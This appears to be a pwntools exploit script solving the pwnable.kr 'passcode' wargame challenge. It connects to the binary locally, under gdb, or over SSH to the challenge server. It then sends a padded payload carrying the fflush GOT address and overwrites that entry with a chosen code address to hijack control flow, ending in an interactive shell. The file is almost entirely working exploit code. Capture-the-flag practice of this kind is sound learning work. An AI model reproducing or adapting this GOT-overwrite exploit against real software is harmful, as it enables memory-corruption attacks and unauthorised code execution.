import argparse
from pwn import *

_p = argparse.ArgumentParser()
_p.add_argument('-d', action="store_true")
_p.add_argument('-r', action="store_true")
args = _p.parse_args()

context.terminal = ['tmux', 'splitw', '-v', '-p', '90']

PROG = './passcode'
elf = ELF(PROG)

gdb_script = ''

def start():
    if args.r:
        _r = ssh('passcode', 'pwnable.kr', 2222, 'guest')
        return _r.process('passcode')
    elif args.d:
        return gdb.debug(PROG, gdb_script)
    else:
        return process(PROG)

### ------------------ EXPLOIT ------------------ ###

r = start()

pay = b'A' * 0x60
pay += p32(elf.got['fflush'])
r.sendline(pay)
r.sendline(str(0x080485d7))

r.interactive()
# Sorry mom.. I got confused about scanf usage :(
